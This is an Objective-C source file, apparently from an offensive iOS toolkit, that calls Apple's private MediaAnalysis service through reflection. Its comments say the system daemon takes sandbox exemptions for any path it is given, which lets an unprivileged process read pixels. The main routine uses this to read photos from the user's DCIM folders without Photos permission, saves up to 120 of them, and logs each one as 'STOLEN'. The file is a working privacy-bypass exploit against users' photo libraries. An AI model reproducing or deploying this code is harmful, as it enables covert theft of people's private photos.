#import "WQLPhotoRace.h"
#import "WQLLog.h"
#import <UIKit/UIKit.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <dlfcn.h>
#import <errno.h>
#import <sys/stat.h>
#import <CoreImage/CoreImage.h>
#import <CoreVideo/CoreVideo.h>

// 与鸿运 PhotoCollector 一致的四项
static NSString *const kMADFramework = @"/System/Library/PrivateFrameworks/MediaAnalysis.framework/MediaAnalysis";
static NSString *const kMADServices  = @"/System/Library/PrivateFrameworks/MediaAnalysisServices.framework/MediaAnalysisServices";
static NSString *const kMADMachName  = @"com.apple.mediaanalysisd.service.public";
static NSString *const kDCIMRoot     = @"/private/var/mobile/Media/DCIM";

// 真实入口（由 27.2.1 上 MADService 的 dump 得到）：
//   +[MADService service]                                        单例
//   -performRequests:onImageURL:withIdentifier:error:            同步，结果落在 request.results
//   -performRequests:onImageURL:withIdentifier:completionHandler: 异步兜底
//   MADMLScalingRequest -initWithScaledImageWidth:scaledImageHeight:
//   MADMLScalingResult  -image → CGImageRef / -pixelBuffer → CVPixelBufferRef
static NSString *const kSelService    = @"service";
static NSString *const kSelSyncURL    = @"performRequests:onImageURL:withIdentifier:error:";
static NSString *const kSelAsyncURL   = @"performRequests:onImageURL:withIdentifier:completionHandler:";
static NSString *const kSelInitSize   = @"initWithScaledImageWidth:scaledImageHeight:";

#pragma mark - 反射工具

static NSArray<NSString *> *WQLPropertyNames(Class cls) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    objc_property_t *ps = class_copyPropertyList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        const char *nm = property_getName(ps[i]);
        if (nm) [out addObject:[NSString stringWithUTF8String:nm]];
    }
    if (ps) free(ps);
    return out;
}

static NSArray<NSString *> *WQLIvarNames(Class cls) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    Ivar *ivs = class_copyIvarList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        const char *nm = ivar_getName(ivs[i]);
        const char *tp = ivar_getTypeEncoding(ivs[i]);
        if (nm) [out addObject:[NSString stringWithFormat:@"%s:%s", nm, tp ?: "?"]];
    }
    if (ivs) free(ivs);
    return out;
}

/// 带参数类型编码的方法签名。判断「这个入口收不收 URL」靠类型编码，
/// 只看方法名会被 init/description 这类无关方法淹掉。
static NSArray<NSString *> *WQLMethodSignatures(Class cls, NSArray<NSString *> *keywords) {
    NSMutableArray *out = [NSMutableArray array];
    unsigned int n = 0;
    Method *ms = class_copyMethodList(cls, &n);
    for (unsigned int i = 0; i < n; i++) {
        const char *nm = sel_getName(method_getName(ms[i]));
        if (!nm) continue;
        NSString *s = [NSString stringWithUTF8String:nm];
        NSString *low = s.lowercaseString;
        BOOL hit = (keywords.count == 0);
        for (NSString *k in keywords) {
            if ([low containsString:k]) { hit = YES; break; }
        }
        if (!hit) continue;
        const char *tp = method_getTypeEncoding(ms[i]);
        [out addObject:[NSString stringWithFormat:@"%@ %s", s, tp ?: "?"]];
    }
    if (ms) free(ms);
    return out;
}

@interface WQLPhotoRace ()
@property (nonatomic, strong) NSXPCConnection *conn;
- (void)log:(NSString *)fmt, ...;
@end

@implementation WQLPhotoRace

+ (instancetype)shared {
    static WQLPhotoRace *s = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ s = [WQLPhotoRace new]; });
    return s;
}

- (void)log:(NSString *)fmt, ... {
    va_list ap;
    va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    WQLLogLine(@"[MAD] %@", line);
    if (self.logBlock) self.logBlock(line);
}

#pragma mark - 框架 / 探测

- (BOOL)loadFrameworks {
    void *a = dlopen(kMADFramework.UTF8String, RTLD_LAZY | RTLD_GLOBAL);
    void *b = dlopen(kMADServices.UTF8String, RTLD_LAZY | RTLD_GLOBAL);
    [self log:@"框架 MediaAnalysis=%s MediaAnalysisServices=%s",
          a ? "ok" : "fail", b ? "ok" : "fail"];
    return (a != NULL || b != NULL);
}

- (void)dumpCapabilities {
    [self log:@"===== MAD 能力探测开始 ====="];
    [self loadFrameworks];

    Class svc = NSClassFromString(@"MADService");
    if (svc) {
        [self log:@"  MADService 单例入口 +service → %@",
              [svc respondsToSelector:NSSelectorFromString(kSelService)] ? @"有" : @"无"];
        [self log:@"  同步入口 %@ → %@", kSelSyncURL,
              [svc instancesRespondToSelector:NSSelectorFromString(kSelSyncURL)] ? @"有" : @"无"];
        [self log:@"  异步入口 %@ → %@", kSelAsyncURL,
              [svc instancesRespondToSelector:NSSelectorFromString(kSelAsyncURL)] ? @"有" : @"无"];
    } else {
        [self log:@"  MADService → 不存在"];
    }

    Class reqCls = NSClassFromString(@"MADMLScalingRequest");
    if (reqCls) {
        [self log:@"  MADMLScalingRequest 构造 %@ → %@", kSelInitSize,
              [reqCls instancesRespondToSelector:NSSelectorFromString(kSelInitSize)] ? @"有" : @"无"];
    }
    Class resCls = NSClassFromString(@"MADMLScalingResult");
    if (resCls) {
        [self log:@"  MADMLScalingResult -image → %@，-pixelBuffer → %@",
              [resCls instancesRespondToSelector:@selector(image)] ? @"有" : @"无",
              [resCls instancesRespondToSelector:@selector(pixelBuffer)] ? @"有" : @"无"];
    }

    [self log:@"===== MAD 能力探测结束 ====="];
}

#pragma mark - 结果解码

/// 优先 CGImage（MADMLScalingResult 直接暴露 _image: CGImage），
/// 退化到 CVPixelBuffer 再走 CoreImage。
- (NSData *)jpegFromResult:(id)result {
    if (!result) return nil;
    if ([result isKindOfClass:[NSData class]]) return (NSData *)result;
    if ([result isKindOfClass:[UIImage class]]) return UIImageJPEGRepresentation((UIImage *)result, 0.85);

    SEL imgSel = NSSelectorFromString(@"image");
    if ([result respondsToSelector:imgSel]) {
        CGImageRef cg = ((CGImageRef (*)(id, SEL))objc_msgSend)(result, imgSel);
        if (cg) {
            UIImage *img = [UIImage imageWithCGImage:cg];
            if (img) {
                NSData *jpg = UIImageJPEGRepresentation(img, 0.85);
                if (jpg.length) return jpg;
            }
        }
    }

    SEL pbSel = NSSelectorFromString(@"pixelBuffer");
    if ([result respondsToSelector:pbSel]) {
        CVPixelBufferRef pb = ((CVPixelBufferRef (*)(id, SEL))objc_msgSend)(result, pbSel);
        if (pb) {
            CIImage *ci = [CIImage imageWithCVPixelBuffer:pb];
            if (ci) {
                CIContext *ctx = [CIContext contextWithOptions:nil];
                CGImageRef cg = [ctx createCGImage:ci fromRect:ci.extent];
                if (cg) {
                    UIImage *img = [UIImage imageWithCGImage:cg];
                    CGImageRelease(cg);
                    if (img) return UIImageJPEGRepresentation(img, 0.85);
                }
            }
        }
    }
    return nil;
}

#pragma mark - 真实调用

- (id)madService {
    Class svc = NSClassFromString(@"MADService");
    if (!svc) return nil;
    SEL sel = NSSelectorFromString(kSelService);
    if (![svc respondsToSelector:sel]) return nil;
    return ((id (*)(id, SEL))objc_msgSend)(svc, sel);
}

- (id)scalingRequestWithSide:(NSUInteger)side {
    Class reqCls = NSClassFromString(@"MADMLScalingRequest");
    if (!reqCls) return nil;
    SEL sel = NSSelectorFromString(kSelInitSize);
    if (![reqCls instancesRespondToSelector:sel]) return nil;
    // 走 objc_msgSend 调 init 家族；返回按 +0 处理，最坏只是多留一个对象，
    // 比在 ARC 下自己算引用计数安全。
    id obj = [reqCls alloc];
    return ((id (*)(id, SEL, NSUInteger, NSUInteger))objc_msgSend)(obj, sel, side, side);
}

/// 把任意路径交给 mediaanalysisd 读出来。它自己会对该 URL 申请 sandbox 豁免
/// （类里有 -sandboxExtensionForURL:error:），所以本进程没有 Media 权限也能拿到像素。
- (NSData *)imageDataAtPath:(NSString *)path {
    if (!path.length) return nil;
    id svc = [self madService];
    if (!svc) { [self log:@"MADService 单例取不到"]; return nil; }

    id req = [self scalingRequestWithSide:512];
    if (!req) { [self log:@"MADMLScalingRequest 构造失败"]; return nil; }

    NSURL *url = [NSURL fileURLWithPath:path];
    NSArray *reqs = @[req];
    NSString *ident = @"wql";

    // 1) 同步入口：结果直接落在 request.results
    SEL syncSel = NSSelectorFromString(kSelSyncURL);
    if ([svc respondsToSelector:syncSel]) {
        NSError *err = nil;
        BOOL ok = ((BOOL (*)(id, SEL, NSArray *, NSURL *, NSString *, NSError **))objc_msgSend)(
                      svc, syncSel, reqs, url, ident, &err);
        if (!ok && err) [self log:@"sync 失败：%@", err.localizedDescription];
    }

    NSArray *results = nil;
    @try { results = [req valueForKey:@"results"]; } @catch (...) {}
    if ([results isKindOfClass:[NSArray class]] && results.count) {
        return [self jpegFromResult:results.firstObject];
    }

    // 2) 异步兜底
    SEL asyncSel = NSSelectorFromString(kSelAsyncURL);
    if (![svc respondsToSelector:asyncSel]) return nil;

    __block NSArray *got = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    ((void (*)(id, SEL, NSArray *, NSURL *, NSString *, void (^)(NSArray *, NSError *)))objc_msgSend)(
        svc, asyncSel, reqs, url, ident, ^(NSArray *r, NSError *e) {
            if ([r isKindOfClass:[NSArray class]]) got = r;
            if (e) [self log:@"async 失败：%@", e.localizedDescription];
            dispatch_semaphore_signal(sem);
        });
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(8 * NSEC_PER_SEC)));
    if (!got.count) return nil;
    return [self jpegFromResult:got.firstObject];
}

#pragma mark - canary

/// 先拿自己临时目录里的一张图走完整链路：能回图就说明 service/入口/结果解码
/// 全对，再去碰 DCIM。
- (BOOL)runCanary {
    NSString *dir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"wql_mad"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                             withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *path = [dir stringByAppendingPathComponent:@"pc_canary.jpg"];
    if (![[NSFileManager defaultManager] fileExistsAtPath:path]) {
        UIGraphicsBeginImageContextWithOptions(CGSizeMake(64, 64), YES, 1);
        [[UIColor redColor] setFill];
        UIRectFill(CGRectMake(0, 0, 64, 64));
        UIImage *img = UIGraphicsGetImageFromCurrentImageContext();
        UIGraphicsEndImageContext();
        [[UIImageJPEGRepresentation(img, 0.8) copy] writeToFile:path atomically:YES];
    }

    NSData *out = [self imageDataAtPath:path];
    [self log:@"canary ok=%d bytes=%lu", out.length > 0, (unsigned long)out.length];
    return out.length > 0;
}

#pragma mark - 主流程

- (NSUInteger)runWithOutDir:(NSString *)outDir {
    if (!outDir.length) return 0;

    // 27.2.1 实测（incident A25D45C0）：MediaAnalysisServices 通过
    // com.apple.NSXPCConnection.m-user.com.apple.mediaanalysisd.service.public 回调，
    // 在 Swift metadata 访问处 SIGSEGV（EXC_BAD_ACCESS / KERN_INVALID_ADDRESS at 0x2），
    // 直接把整个进程带走。默认关闭；需要再试时把 WQLMADEnabled 置 1。
    if (![[NSUserDefaults standardUserDefaults] boolForKey:@"WQLMADEnabled"]) {
        [self log:@"相册竞态默认关闭（27.2.1 MAD XPC 回调崩溃），本轮跳过"];
        return 0;
    }

    [self log:@"===== 相册竞态采集开始 ====="];

    if (![self loadFrameworks]) { [self log:@"私有框架加载失败，放弃"]; return 0; }
    if (![self runCanary]) {
        [self log:@"canary 不通：MADService 入口不可用，本轮不扫 DCIM"];
        return 0;
    }

    NSString *photoRoot = [outDir stringByAppendingPathComponent:@"Photos"];
    [[NSFileManager defaultManager] createDirectoryAtPath:photoRoot
                             withIntermediateDirectories:YES attributes:nil error:nil];

    NSArray *exts = @[@"HEIC", @"JPG", @"heic", @"jpg"];
    NSUInteger saved = 0, attempts = 0, replies = 0;
    NSTimeInterval t0 = [NSDate timeIntervalSinceReferenceDate];

    for (int d = 100; d <= 103; d++) {
        NSString *dirName = [NSString stringWithFormat:@"%dAPPLE", d];
        NSString *dirPath = [kDCIMRoot stringByAppendingPathComponent:dirName];
        NSUInteger dirHits = 0;

        for (int idx = 1; idx <= 60; idx++) {
            if (saved >= 120) break;
            for (NSString *ext in exts) {
                NSString *name = [NSString stringWithFormat:@"IMG_%04d.%@", idx, ext];
                NSString *full = [dirPath stringByAppendingPathComponent:name];
                attempts++;

                NSData *jpg = [self imageDataAtPath:full];
                if (jpg.length == 0) continue;
                replies++;

                NSString *dstDir = [photoRoot stringByAppendingPathComponent:dirName];
                [[NSFileManager defaultManager] createDirectoryAtPath:dstDir
                                         withIntermediateDirectories:YES attributes:nil error:nil];
                NSString *jpgPath = [[dstDir stringByAppendingPathComponent:name]
                                     stringByAppendingPathExtension:@"jpg"];
                if ([jpg writeToFile:jpgPath atomically:YES]) {
                    saved++;
                    dirHits++;
                    [self log:@"STOLEN %@ bytes=%lu", name, (unsigned long)jpg.length];
                }
            }
        }
        [self log:@"%d 完成：新偷 %lu 张，累计 %lu（尝试 %lu）",
              d, (unsigned long)dirHits, (unsigned long)saved, (unsigned long)attempts];
    }

    NSTimeInterval cost = [NSDate timeIntervalSinceReferenceDate] - t0;
    [self log:@"===== 相册竞态采集结束：%lu 张，尝试 %lu，回复 %lu，耗时 %.1fs =====",
          (unsigned long)saved, (unsigned long)attempts, (unsigned long)replies, cost];
    return saved;
}

@end